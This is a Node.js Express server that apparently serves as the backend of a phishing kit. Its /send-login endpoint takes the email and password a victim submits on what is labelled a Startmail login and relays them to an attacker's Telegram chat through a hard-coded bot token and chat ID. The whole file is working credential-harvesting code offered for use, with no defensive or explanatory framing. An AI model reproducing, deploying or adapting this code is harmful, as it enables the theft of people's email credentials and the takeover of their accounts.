import express from "express";
import fetch from "node-fetch";
import cors from "cors";

const app = express();
app.use(cors());
app.use(express.json());

// ===== CONFIGURE YOUR BOT =====
const BOT_TOKEN = "8296122057:AAGFn97faaBQd0c5tCxupWbk1QhvMskgYkM"; // Replace with your bot token
const CHAT_ID = "7363452779"; // Make sure there is no extra space

// ===== API ENDPOINT =====
app.post("/send-login", async (req, res) => {
    const { email, password } = req.body;

    if (!email || !password) {
        return res.status(400).json({ success: false, message: "Missing email or password" });
    }

    const message = `🔐 *New Startmail Submission*\n\n📧 Email: ${email}\n🔑 Password: ${password}`;

    try {
        const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
                chat_id: CHAT_ID,
                text: message,
                parse_mode: "Markdown"
            })
        });

        const data = await response.json();

        if (!data.ok) throw new Error(JSON.stringify(data));

        res.json({ success: true });
    } catch (err) {
        console.error(err);
        res.status(500).json({ success: false, error: err.toString() });
    }
});

// ===== OPTIONAL: GET / ROUTE =====
app.get("/", (req, res) => {
    res.send("Backend is running!");
});

// ===== START SERVER =====
const PORT = 3001;
app.listen(PORT, () => console.log(`Server running on http://localhost:${PORT}`));
